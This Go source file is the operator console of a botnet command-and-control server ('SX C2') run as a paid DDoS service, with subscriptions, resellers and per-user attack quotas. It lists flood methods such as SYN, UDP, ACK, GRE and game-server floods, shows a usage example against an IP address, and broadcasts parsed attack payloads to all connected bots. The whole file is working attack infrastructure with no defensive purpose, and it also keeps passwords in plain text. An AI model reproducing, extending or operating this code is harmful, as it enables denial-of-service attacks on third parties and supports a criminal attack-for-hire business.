package main

import (
	"fmt"
	"math/rand"
	"net"
	"strconv"
	"strings"
	"time"

	"github.com/alexeyco/simpletable"
)

type CaptchaToken struct {
	Token     string
	ValidTime time.Time
}

var captchaTokens = make(map[string]CaptchaToken)

func generateRandomCaptcha() string {
	const charset = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
	rand.Seed(time.Now().UnixNano())
	token := make([]byte, 6)
	for i := range token {
		token[i] = charset[rand.Intn(len(charset))]
	}
	return string(token)
}

func GenerateCaptcha() string {
	token := generateRandomCaptcha()
	captchaTokens[token] = CaptchaToken{
		Token:     token,
		ValidTime: time.Now().Add(5 * time.Minute),
	}
	return token
}

func showDashboard(conn net.Conn, account *User) {
	expiry := time.Until(time.Unix(account.Expiry, 0))
	days := int(expiry.Hours() / 24)
	hours := int(expiry.Hours()) % 24

	ongoing, _ := OngoingAttacks(time.Now())
	daily, _ := UserOngoingAttacks(account.Username,
		time.Date(time.Now().Year(), time.Now().Month(), time.Now().Day(), 0, 0, 0, 0, time.Now().Location()))

	conn.Write([]byte(fmt.Sprintf(
		"\r\n%s╔══════════════════════════════════════════════╗%s\r\n",
		DarkBlue, Reset)))
	conn.Write([]byte(fmt.Sprintf(
		"%s║%s  %-44s%s║%s\r\n",
		DarkBlue, Bold+Cyan, fmt.Sprintf("  Welcome, %s", account.Username), Reset+DarkBlue, Reset)))
	conn.Write([]byte(fmt.Sprintf(
		"%s╠══════════════════════════════════════════════╣%s\r\n",
		DarkBlue, Reset)))
	conn.Write([]byte(fmt.Sprintf(
		"%s║%s  %-20s%s%-24s%s║%s\r\n",
		DarkBlue, Gray, "Bots Online", Green, fmt.Sprintf("%d", len(Clients)), DarkBlue, Reset)))
	conn.Write([]byte(fmt.Sprintf(
		"%s║%s  %-20s%s%-24s%s║%s\r\n",
		DarkBlue, Gray, "Global Slots", Cyan, fmt.Sprintf("%d / %d", len(ongoing), Options.Templates.Attacks.MaximumOngoing), DarkBlue, Reset)))
	conn.Write([]byte(fmt.Sprintf(
		"%s║%s  %-20s%s%-24s%s║%s\r\n",
		DarkBlue, Gray, "Daily Attacks", Yellow, fmt.Sprintf("%d / %d", len(daily), account.MaxDaily), DarkBlue, Reset)))
	conn.Write([]byte(fmt.Sprintf(
		"%s║%s  %-20s%s%-24s%s║%s\r\n",
		DarkBlue, Gray, "Max Duration", White, fmt.Sprintf("%ds", account.Maxtime), DarkBlue, Reset)))
	conn.Write([]byte(fmt.Sprintf(
		"%s║%s  %-20s%s%-24s%s║%s\r\n",
		DarkBlue, Gray, "Cooldown", White, fmt.Sprintf("%ds", account.Cooldown), DarkBlue, Reset)))

	var expireStr string
	if days < 0 {
		expireStr = Red + "EXPIRED" + Reset
	} else {
		expireStr = fmt.Sprintf("%s%dd %dh%s", Green, days, hours, Reset)
	}
	conn.Write([]byte(fmt.Sprintf(
		"%s║%s  %-20s%-24s%s║%s\r\n",
		DarkBlue, Gray, "Subscription", expireStr, DarkBlue, Reset)))
	conn.Write([]byte(fmt.Sprintf(
		"%s╚══════════════════════════════════════════════╝%s\r\n\r\n",
		DarkBlue, Reset)))
}

func Admin(conn net.Conn) {
	defer conn.Close()

	// terminal init
	conn.Write([]byte("\x1bc\xFF\xFB\x01\xFF\xFB\x03\xFF\xFC\x22\033]0;SX C2\007"))
	conn.Read(make([]byte, 32))

	ClearScreen(conn)
	ShowColoredBanner(conn)

	// --- CAPTCHA FIRST ---
	captcha := GenerateCaptcha()
	conn.Write([]byte(fmt.Sprintf(
		"%s╔═══════════════════════════╗%s\r\n",
		DarkBlue, Reset)))
	conn.Write([]byte(fmt.Sprintf(
		"%s║%s  Captcha: %s%s%-16s%s%s║%s\r\n",
		DarkBlue, Gray, Bold+Yellow, Reset+BgDark, captcha, Reset, DarkBlue, Reset)))
	conn.Write([]byte(fmt.Sprintf(
		"%s╚═══════════════════════════╝%s\r\n",
		DarkBlue, Reset)))

	captchaInput, err := Read(conn, ColorPrompt+"captcha: "+Reset, "", 10)
	if err != nil || captchaInput != captcha {
		conn.Write([]byte(ErrorMsg("Captcha failed!") + "\r\n"))
		time.Sleep(1 * time.Second)
		return
	}

	// --- USERNAME ---
	username, err := Read(conn, ColorPrompt+"username: "+Reset, "", 20)
	if err != nil {
		return
	}

	account, err := FindUser(username)
	if err != nil || account == nil {
		conn.Write([]byte(ErrorMsg("Invalid credentials!") + "\r\n"))
		time.Sleep(500 * time.Millisecond)
		return
	}

	// --- PASSWORD ---
	password, err := Read(conn, ColorPrompt+"password: "+Reset, "*", 20)
	if err != nil {
		return
	}
	if password != account.Password {
		conn.Write([]byte(ErrorMsg("Invalid credentials!") + "\r\n"))
		time.Sleep(500 * time.Millisecond)
		return
	}

	// --- FORCE PASSWORD CHANGE ---
	if account.NewUser {
		conn.Write([]byte(WarningMsg("You must change your password before continuing.") + "\r\n"))
		newpassword, err := Read(conn, ColorPrompt+"new password: "+Reset, "*", 20)
		if err != nil {
			return
		}
		if err := ModifyField(account, "password", newpassword); err != nil {
			conn.Write([]byte(ErrorMsg("Failed to change password!") + "\r\n"))
			return
		}
		ModifyField(account, "newuser", false)
		account.Password = newpassword
		account.NewUser = false
		conn.Write([]byte(SuccessMsg("Password changed!") + "\r\n"))
		time.Sleep(1 * time.Second)
	}

	// --- EXPIRY CHECK ---
	if account.Expiry <= time.Now().Unix() {
		conn.Write([]byte(ErrorMsg("Subscription expired! Contact your provider.") + "\r\n"))
		time.Sleep(5 * time.Second)
		return
	}

	session := NewSession(conn, account)
	defer delete(Sessions, session.Opened.Unix())

	ClearScreen(conn)
	ShowColoredBanner(conn)
	showDashboard(conn, account)

	for {
		command, err := ReadWithHistory(conn, Prompt(session.User.Username), "", 60, session.History)
		if err != nil {
			return
		}

		session.History = append(session.History, command)
		args := strings.Split(strings.TrimSpace(command), " ")
		cmd := strings.ToLower(args[0])

		ClearScreen(conn)
		ShowColoredBanner(conn)
		showDashboard(conn, account)

		switch cmd {

		case "":
			continue

		case "clear", "cls", "c":
			session.History = make([]string, 0)
			continue

		case "help", "?", "h":
			conn.Write([]byte(fmt.Sprintf(" %s%-12s%s %s→%s  %s%s%s\r\n", LightCyan, "ongoing", Reset, DarkCyan, Reset, White, "View ongoing attacks", Reset)))
			conn.Write([]byte(fmt.Sprintf(" %s%-12s%s %s→%s  %s%s%s\r\n", LightCyan, "methods", Reset, DarkCyan, Reset, White, "View attack methods", Reset)))
			conn.Write([]byte(fmt.Sprintf(" %s%-12s%s %s→%s  %s%s%s\r\n", LightCyan, "bots", Reset, DarkCyan, Reset, White, "View bots online", Reset)))
			conn.Write([]byte(fmt.Sprintf(" %s%-12s%s %s→%s  %s%s%s\r\n", LightCyan, "clear", Reset, DarkCyan, Reset, White, "Clear terminal", Reset)))
			if session.User.Admin {
				conn.Write([]byte(fmt.Sprintf(" %s%-12s%s %s→%s  %s%s%s\r\n", Yellow, "users", Reset, Orange, Reset, White, "List all users", Reset)))
				conn.Write([]byte(fmt.Sprintf(" %s%-12s%s %s→%s  %s%s%s\r\n", Yellow, "create", Reset, Orange, Reset, White, "Create user", Reset)))
				conn.Write([]byte(fmt.Sprintf(" %s%-12s%s %s→%s  %s%s%s\r\n", Yellow, "remove", Reset, Orange, Reset, White, "Remove user", Reset)))
				conn.Write([]byte(fmt.Sprintf(" %s%-12s%s %s→%s  %s%s%s\r\n", Yellow, "sessions", Reset, Orange, Reset, White, "Active sessions", Reset)))
				conn.Write([]byte(fmt.Sprintf(" %s%-12s%s %s→%s  %s%s%s\r\n", Yellow, "broadcast", Reset, Orange, Reset, White, "Broadcast message", Reset)))
				conn.Write([]byte(fmt.Sprintf(" %s%-12s%s %s→%s  %s%s%s\r\n", Yellow, "attacks", Reset, Orange, Reset, White, "Toggle attacks", Reset)))
				conn.Write([]byte(fmt.Sprintf(" %s%-12s%s %s→%s  %s%s%s\r\n", Yellow, "days", Reset, Orange, Reset, White, "Set expiry days", Reset)))
				conn.Write([]byte(fmt.Sprintf(" %s%-12s%s %s→%s  %s%s%s\r\n", Yellow, "maxtime", Reset, Orange, Reset, White, "Set max time", Reset)))
				conn.Write([]byte(fmt.Sprintf(" %s%-12s%s %s→%s  %s%s%s\r\n", Yellow, "cooldown", Reset, Orange, Reset, White, "Set cooldown", Reset)))
				conn.Write([]byte(fmt.Sprintf(" %s%-12s%s %s→%s  %s%s%s\r\n", Yellow, "max_daily", Reset, Orange, Reset, White, "Set daily limit", Reset)))
				conn.Write([]byte(fmt.Sprintf(" %s%-12s%s %s→%s  %s%s%s\r\n", Yellow, "admin", Reset, Orange, Reset, White, "Toggle admin", Reset)))
				conn.Write([]byte(fmt.Sprintf(" %s%-12s%s %s→%s  %s%s%s\r\n", Yellow, "reseller", Reset, Orange, Reset, White, "Toggle reseller", Reset)))
				conn.Write([]byte(fmt.Sprintf(" %s%-12s%s %s→%s  %s%s%s\r\n", Yellow, "api", Reset, Orange, Reset, White, "Toggle API", Reset)))
			}

		case "methods", "method", "syntax":
			conn.Write([]byte(fmt.Sprintf(" %s%-15s%s %s→%s  %s%s%s\r\n", Blue, ".synflood", Reset, DarkCyan, Reset, White, "TCP SYN flood", Reset)))
			conn.Write([]byte(fmt.Sprintf(" %s%-15s%s %s→%s  %s%s%s\r\n", Blue, ".udpthread", Reset, DarkCyan, Reset, White, "UDP flood with threads", Reset)))
			conn.Write([]byte(fmt.Sprintf(" %s%-15s%s %s→%s  %s%s%s\r\n", Blue, ".ackflood", Reset, DarkCyan, Reset, White, "TCP ACK flood", Reset)))
			conn.Write([]byte(fmt.Sprintf(" %s%-15s%s %s→%s  %s%s%s\r\n", Blue, ".ppsflood", Reset, DarkCyan, Reset, White, "UDP high PPS flood", Reset)))
			conn.Write([]byte(fmt.Sprintf(" %s%-15s%s %s→%s  %s%s%s\r\n", Blue, ".sackflood", Reset, DarkCyan, Reset, White, "TCP SACK flood", Reset)))
			conn.Write([]byte(fmt.Sprintf(" %s%-15s%s %s→%s  %s%s%s\r\n", Blue, ".tcpsocket", Reset, DarkCyan, Reset, White, "TCP high CPS flood", Reset)))
			conn.Write([]byte(fmt.Sprintf(" %s%-15s%s %s→%s  %s%s%s\r\n", Blue, ".tcpstream", Reset, DarkCyan, Reset, White, "TCP stream flood", Reset)))
			conn.Write([]byte(fmt.Sprintf(" %s%-15s%s %s→%s  %s%s%s\r\n", Blue, ".stdhex", Reset, DarkCyan, Reset, White, "UDP random hex flood", Reset)))
			conn.Write([]byte(fmt.Sprintf(" %s%-15s%s %s→%s  %s%s%s\r\n", Blue, ".vseflood", Reset, DarkCyan, Reset, White, "Valve Source Engine flood", Reset)))
			conn.Write([]byte(fmt.Sprintf(" %s%-15s%s %s→%s  %s%s%s\r\n", Blue, ".greip", Reset, DarkCyan, Reset, White, "GRE IP flood", Reset)))
			conn.Write([]byte(fmt.Sprintf(" %s%-15s%s %s→%s  %s%s%s\r\n", Blue, ".tcpwra", Reset, DarkCyan, Reset, White, "TCP game flood", Reset)))
			conn.Write([]byte(fmt.Sprintf(" %s%-15s%s %s→%s  %s%s%s\r\n\r\n", Blue, ".stomp", Reset, DarkCyan, Reset, White, "Handshake bypass flood", Reset)))
			conn.Write([]byte(fmt.Sprintf("%s──────────────────────────────────────────────%s\r\n", Gray, Reset)))
			conn.Write([]byte(fmt.Sprintf(" %sUsage:%s %s.synflood 1.1.1.1 60 dport=80%s\r\n", ColorInfo, Reset, LightCyan, Reset)))
			conn.Write([]byte(fmt.Sprintf("%s──────────────────────────────────────────────%s\r\n", Gray, Reset)))

		case "bots":
			conn.Write([]byte(fmt.Sprintf("%sTotal:%s %s%d%s bots connected\r\n", Bold+White, Reset, Green, len(Clients), Reset)))
			if session.User.Admin {
				for source, amount := range SortClients(make(map[string]int)) {
					conn.Write([]byte(fmt.Sprintf(" %s%-15s%s %s→%s  %s%d%s bots\r\n", LightCyan, source, Reset, DarkCyan, Reset, Green, amount, Reset)))
				}
			}

		case "ongoing":
			tbl := simpletable.New()
			tbl.Header = &simpletable.Header{Cells: []*simpletable.Cell{
				{Align: simpletable.AlignCenter, Text: Blue + "#" + Reset},
				{Align: simpletable.AlignCenter, Text: Cyan + "Target" + Reset},
				{Align: simpletable.AlignCenter, Text: Cyan + "Duration" + Reset},
				{Align: simpletable.AlignCenter, Text: Cyan + "User" + Reset},
				{Align: simpletable.AlignCenter, Text: Cyan + "Finish" + Reset},
			}}
			ongoing, err := OngoingAttacks(time.Now())
			if err != nil {
				conn.Write([]byte(ErrorMsg("Failed to fetch attacks") + "\r\n"))
				continue
			}
			if len(ongoing) == 0 {
				conn.Write([]byte(InfoMsg("No ongoing attacks") + "\r\n"))
				continue
			}
			for i, atk := range ongoing {
				tbl.Body.Cells = append(tbl.Body.Cells, []*simpletable.Cell{
					{Align: simpletable.AlignCenter, Text: Yellow + fmt.Sprint(i+1) + Reset},
					{Align: simpletable.AlignCenter, Text: LightCyan + atk.Target + Reset},
					{Align: simpletable.AlignCenter, Text: White + fmt.Sprint(atk.Duration) + "s" + Reset},
					{Align: simpletable.AlignCenter, Text: White + atk.User + Reset},
					{Align: simpletable.AlignCenter, Text: Green + fmt.Sprintf("%.1fs", time.Until(time.Unix(atk.Finish, 0)).Seconds()) + Reset},
				})
			}
			tbl.SetStyle(simpletable.StyleCompactLite)
			conn.Write([]byte(strings.ReplaceAll(tbl.String(), "\n", "\r\n") + "\r\n"))

		case "sessions":
			if !session.User.Admin {
				conn.Write([]byte(ErrorMsg("Admin only") + "\r\n"))
				continue
			}
			tbl := simpletable.New()
			tbl.Header = &simpletable.Header{Cells: []*simpletable.Cell{
				{Align: simpletable.AlignCenter, Text: Blue + "#" + Reset},
				{Align: simpletable.AlignCenter, Text: Cyan + "User" + Reset},
				{Align: simpletable.AlignCenter, Text: Cyan + "IP" + Reset},
				{Align: simpletable.AlignCenter, Text: Cyan + "Admin" + Reset},
			}}
			i := 1
			for _, s := range Sessions {
				ip := strings.Join(strings.Split(s.Conn.RemoteAddr().String(), ":")[:len(strings.Split(s.Conn.RemoteAddr().String(), ":"))-1], ":")
				tbl.Body.Cells = append(tbl.Body.Cells, []*simpletable.Cell{
					{Align: simpletable.AlignCenter, Text: Yellow + fmt.Sprint(i) + Reset},
					{Align: simpletable.AlignCenter, Text: LightCyan + s.User.Username + Reset},
					{Align: simpletable.AlignCenter, Text: Gray + ip + Reset},
					{Align: simpletable.AlignCenter, Text: FormatBoolColored(s.User.Admin)},
				})
				i++
			}
			tbl.SetStyle(simpletable.StyleCompactLite)
			conn.Write([]byte(strings.ReplaceAll(tbl.String(), "\n", "\r\n") + "\r\n"))

		case "users":
			if !session.User.Admin {
				conn.Write([]byte(ErrorMsg("Admin only") + "\r\n"))
				continue
			}
			users, err := GetUsers()
			if err != nil {
				conn.Write([]byte(ErrorMsg("DB error: "+err.Error()) + "\r\n"))
				continue
			}
			tbl := simpletable.New()
			tbl.Header = &simpletable.Header{Cells: []*simpletable.Cell{
				{Align: simpletable.AlignCenter, Text: Blue + "#" + Reset},
				{Align: simpletable.AlignCenter, Text: Cyan + "User" + Reset},
				{Align: simpletable.AlignCenter, Text: Cyan + "Maxtime" + Reset},
				{Align: simpletable.AlignCenter, Text: Cyan + "Cooldown" + Reset},
				{Align: simpletable.AlignCenter, Text: Cyan + "Daily" + Reset},
				{Align: simpletable.AlignCenter, Text: Cyan + "Expires" + Reset},
				{Align: simpletable.AlignCenter, Text: Cyan + "Admin" + Reset},
				{Align: simpletable.AlignCenter, Text: Cyan + "Reseller" + Reset},
				{Align: simpletable.AlignCenter, Text: Cyan + "API" + Reset},
			}}
			for _, u := range users {
				exp := time.Until(time.Unix(u.Expiry, 0))
				expStr := fmt.Sprintf("%dd %dh", int(exp.Hours()/24), int(exp.Hours())%24)
				if exp < 0 {
					expStr = Red + "EXPIRED" + Reset
				}
				tbl.Body.Cells = append(tbl.Body.Cells, []*simpletable.Cell{
					{Align: simpletable.AlignCenter, Text: Yellow + fmt.Sprint(u.ID) + Reset},
					{Align: simpletable.AlignCenter, Text: LightCyan + u.Username + Reset},
					{Align: simpletable.AlignCenter, Text: White + fmt.Sprint(u.Maxtime) + "s" + Reset},
					{Align: simpletable.AlignCenter, Text: White + fmt.Sprint(u.Cooldown) + "s" + Reset},
					{Align: simpletable.AlignCenter, Text: White + fmt.Sprint(u.MaxDaily) + Reset},
					{Align: simpletable.AlignCenter, Text: expStr},
					{Align: simpletable.AlignCenter, Text: FormatBoolColored(u.Admin)},
					{Align: simpletable.AlignCenter, Text: FormatBoolColored(u.Reseller)},
					{Align: simpletable.AlignCenter, Text: FormatBoolColored(u.API)},
				})
			}
			tbl.SetStyle(simpletable.StyleCompactLite)
			conn.Write([]byte(strings.ReplaceAll(tbl.String(), "\n", "\r\n") + "\r\n"))

		case "create":
			if !session.User.Admin && !session.User.Reseller {
				conn.Write([]byte(ErrorMsg("Admin/Reseller only") + "\r\n"))
				continue
			}
			fields := map[string]string{}
			order := []string{"username", "password", "days"}
			for i, key := range order {
				if i+1 < len(args) {
					fields[key] = args[i+1]
				} else {
					val, err := Read(conn, ColorPrompt+key+": "+Reset, "", 40)
					if err != nil {
						return
					}
					fields[key] = val
				}
			}
			if usr, _ := FindUser(fields["username"]); usr != nil {
				conn.Write([]byte(WarningMsg("User already exists!") + "\r\n"))
				continue
			}
			expDays, err := strconv.Atoi(fields["days"])
			if err != nil {
				conn.Write([]byte(ErrorMsg("Days must be a number") + "\r\n"))
				continue
			}
			err = CreateUser(&User{
				Username: fields["username"],
				Password: fields["password"],
				Admin:    false,
				API:      Options.Templates.Database.Defaults.API,
				Reseller: false,
				NewUser:  true,
				Maxtime:  Options.Templates.Database.Defaults.Maxtime,
				Cooldown: Options.Templates.Database.Defaults.Cooldown,
				Conns:    Options.Templates.Database.Defaults.Concurrents,
				MaxDaily: Options.Templates.Database.Defaults.MaxDaily,
				Expiry:   time.Now().Add(time.Duration(expDays) * 24 * time.Hour).Unix(),
			})
			if err != nil {
				conn.Write([]byte(ErrorMsg("Failed to create user: "+err.Error()) + "\r\n"))
				continue
			}
			conn.Write([]byte(SuccessMsg(fmt.Sprintf("User '%s' created (%d days)", fields["username"], expDays)) + "\r\n"))

		case "remove":
			if !session.User.Admin {
				conn.Write([]byte(ErrorMsg("Admin only") + "\r\n"))
				continue
			}
			if len(args) < 2 {
				conn.Write([]byte(ErrorMsg("Usage: remove <username>") + "\r\n"))
				continue
			}
			if usr, _ := FindUser(args[1]); usr == nil {
				conn.Write([]byte(ErrorMsg("User not found") + "\r\n"))
				continue
			}
			if err := RemoveUser(args[1]); err != nil {
				conn.Write([]byte(ErrorMsg("Failed: "+err.Error()) + "\r\n"))
				continue
			}
			conn.Write([]byte(SuccessMsg(fmt.Sprintf("User '%s' removed", args[1])) + "\r\n"))

		case "broadcast":
			if !session.User.Admin {
				conn.Write([]byte(ErrorMsg("Admin only") + "\r\n"))
				continue
			}
			msg := strings.Join(args[1:], " ")
			for _, s := range Sessions {
				s.Conn.Write([]byte(fmt.Sprintf("\x1b[0m\x1b7\x1b[1A\r\x1b[2K %s[BROADCAST]%s %s%s%s\x1b8",
					Bold+Yellow, Reset, White, msg, Reset)))
			}
			conn.Write([]byte(SuccessMsg(fmt.Sprintf("Sent to %d sessions", len(Sessions))) + "\r\n"))

		case "attacks":
			if !session.User.Admin {
				conn.Write([]byte(ErrorMsg("Admin only") + "\r\n"))
				continue
			}
			if len(args) < 2 {
				conn.Write([]byte(InfoMsg("Usage: attacks <enable|disable|global <n>|reset_user <user>>") + "\r\n"))
				continue
			}
			switch args[1] {
			case "enable":
				Attacks = true
				conn.Write([]byte(SuccessMsg("Attacks enabled") + "\r\n"))
			case "disable":
				Attacks = false
				conn.Write([]byte(WarningMsg("Attacks disabled") + "\r\n"))
			case "global":
				if len(args) < 3 {
					conn.Write([]byte(ErrorMsg("Provide a number") + "\r\n"))
					continue
				}
				n, err := strconv.Atoi(args[2])
				if err != nil {
					conn.Write([]byte(ErrorMsg("Invalid number") + "\r\n"))
					continue
				}
				Options.Templates.Attacks.MaximumOngoing = n
				conn.Write([]byte(SuccessMsg(fmt.Sprintf("Global cap set to %d", n)) + "\r\n"))
			case "reset_user":
				if len(args) < 3 {
					conn.Write([]byte(ErrorMsg("Provide a username") + "\r\n"))
					continue
				}
				if err := CleanAttacksForUser(args[2]); err != nil {
					conn.Write([]byte(ErrorMsg("Failed") + "\r\n"))
					continue
				}
				conn.Write([]byte(SuccessMsg(fmt.Sprintf("Attack logs cleared for %s", args[2])) + "\r\n"))
			}

		case "days":
			if !session.User.Admin {
				conn.Write([]byte(ErrorMsg("Admin only") + "\r\n"))
				continue
			}
			if len(args) < 3 {
				conn.Write([]byte(ErrorMsg("Usage: days <n> <username>") + "\r\n"))
				continue
			}
			n, err := strconv.Atoi(args[1])
			if err != nil {
				conn.Write([]byte(ErrorMsg("Invalid number") + "\r\n"))
				continue
			}
			usr, err := FindUser(args[2])
			if err != nil || usr == nil {
				conn.Write([]byte(ErrorMsg("User not found") + "\r\n"))
				continue
			}
			ModifyField(usr, "expiry", time.Now().Add(time.Duration(n)*24*time.Hour).Unix())
			conn.Write([]byte(SuccessMsg(fmt.Sprintf("Expiry set to %d days for %s", n, args[2])) + "\r\n"))

		case "maxtime":
			if !session.User.Admin {
				conn.Write([]byte(ErrorMsg("Admin only") + "\r\n"))
				continue
			}
			if len(args) < 3 {
				conn.Write([]byte(ErrorMsg("Usage: maxtime <seconds> <username>") + "\r\n"))
				continue
			}
			n, err := strconv.Atoi(args[1])
			if err != nil {
				conn.Write([]byte(ErrorMsg("Invalid number") + "\r\n"))
				continue
			}
			usr, _ := FindUser(args[2])
			if usr == nil {
				conn.Write([]byte(ErrorMsg("User not found") + "\r\n"))
				continue
			}
			ModifyField(usr, "maxtime", n)
			conn.Write([]byte(SuccessMsg(fmt.Sprintf("Maxtime set to %ds for %s", n, args[2])) + "\r\n"))

		case "cooldown":
			if !session.User.Admin {
				conn.Write([]byte(ErrorMsg("Admin only") + "\r\n"))
				continue
			}
			if len(args) < 3 {
				conn.Write([]byte(ErrorMsg("Usage: cooldown <seconds> <username>") + "\r\n"))
				continue
			}
			n, err := strconv.Atoi(args[1])
			if err != nil {
				conn.Write([]byte(ErrorMsg("Invalid number") + "\r\n"))
				continue
			}
			usr, _ := FindUser(args[2])
			if usr == nil {
				conn.Write([]byte(ErrorMsg("User not found") + "\r\n"))
				continue
			}
			ModifyField(usr, "cooldown", n)
			conn.Write([]byte(SuccessMsg(fmt.Sprintf("Cooldown set to %ds for %s", n, args[2])) + "\r\n"))

		case "max_daily":
			if !session.User.Admin {
				conn.Write([]byte(ErrorMsg("Admin only") + "\r\n"))
				continue
			}
			if len(args) < 3 {
				conn.Write([]byte(ErrorMsg("Usage: max_daily <n> <username>") + "\r\n"))
				continue
			}
			n, err := strconv.Atoi(args[1])
			if err != nil {
				conn.Write([]byte(ErrorMsg("Invalid number") + "\r\n"))
				continue
			}
			usr, _ := FindUser(args[2])
			if usr == nil {
				conn.Write([]byte(ErrorMsg("User not found") + "\r\n"))
				continue
			}
			ModifyField(usr, "max_daily", n)
			conn.Write([]byte(SuccessMsg(fmt.Sprintf("Max daily set to %d for %s", n, args[2])) + "\r\n"))

		case "admin":
			if !session.User.Admin {
				conn.Write([]byte(ErrorMsg("Admin only") + "\r\n"))
				continue
			}
			if len(args) < 3 {
				conn.Write([]byte(ErrorMsg("Usage: admin <true/false> <username>") + "\r\n"))
				continue
			}
			status, err := strconv.ParseBool(args[1])
			if err != nil {
				conn.Write([]byte(ErrorMsg("Must be true or false") + "\r\n"))
				continue
			}
			usr, _ := FindUser(args[2])
			if usr == nil {
				conn.Write([]byte(ErrorMsg("User not found") + "\r\n"))
				continue
			}
			ModifyField(usr, "admin", status)
			conn.Write([]byte(SuccessMsg(fmt.Sprintf("Admin set to %v for %s", status, args[2])) + "\r\n"))

		case "reseller":
			if !session.User.Admin {
				conn.Write([]byte(ErrorMsg("Admin only") + "\r\n"))
				continue
			}
			if len(args) < 3 {
				conn.Write([]byte(ErrorMsg("Usage: reseller <true/false> <username>") + "\r\n"))
				continue
			}
			status, err := strconv.ParseBool(args[1])
			if err != nil {
				conn.Write([]byte(ErrorMsg("Must be true or false") + "\r\n"))
				continue
			}
			usr, _ := FindUser(args[2])
			if usr == nil {
				conn.Write([]byte(ErrorMsg("User not found") + "\r\n"))
				continue
			}
			ModifyField(usr, "reseller", status)
			conn.Write([]byte(SuccessMsg(fmt.Sprintf("Reseller set to %v for %s", status, args[2])) + "\r\n"))

		case "api":
			if !session.User.Admin && !session.User.Reseller {
				conn.Write([]byte(ErrorMsg("Admin/Reseller only") + "\r\n"))
				continue
			}
			if len(args) < 3 {
				conn.Write([]byte(ErrorMsg("Usage: api <true/false> <username>") + "\r\n"))
				continue
			}
			status, err := strconv.ParseBool(args[1])
			if err != nil {
				conn.Write([]byte(ErrorMsg("Must be true or false") + "\r\n"))
				continue
			}
			usr, _ := FindUser(args[2])
			if usr == nil {
				conn.Write([]byte(ErrorMsg("User not found") + "\r\n"))
				continue
			}
			ModifyField(usr, "api", status)
			conn.Write([]byte(SuccessMsg(fmt.Sprintf("API set to %v for %s", status, args[2])) + "\r\n"))

		default:
			attack, ok := IsMethod(cmd)
			if !ok || attack == nil {
				conn.Write([]byte(fmt.Sprintf("%s`%s%s%s`%s not found — type %shelp%s\r\n",
					Gray, Red, cmd, Gray, Reset, LightCyan, Reset)))
				continue
			}
			payload, err := attack.Parse(args, account)
			if err != nil {
				conn.Write([]byte(ErrorMsg(fmt.Sprint(err)) + "\r\n"))
				continue
			}
			bytes, err := payload.Bytes()
			if err != nil {
				conn.Write([]byte(ErrorMsg(fmt.Sprint(err)) + "\r\n"))
				continue
			}
			BroadcastClients(bytes)
			n := len(Clients)
			word := "devices"
			if n == 1 {
				word = "device"
			}
			conn.Write([]byte(SuccessMsg(fmt.Sprintf("Sent to %d %s", n, word)) + "\r\n"))
		}
	}
}

func FormatBool(b bool) string {
	return FormatBoolColored(b)
}

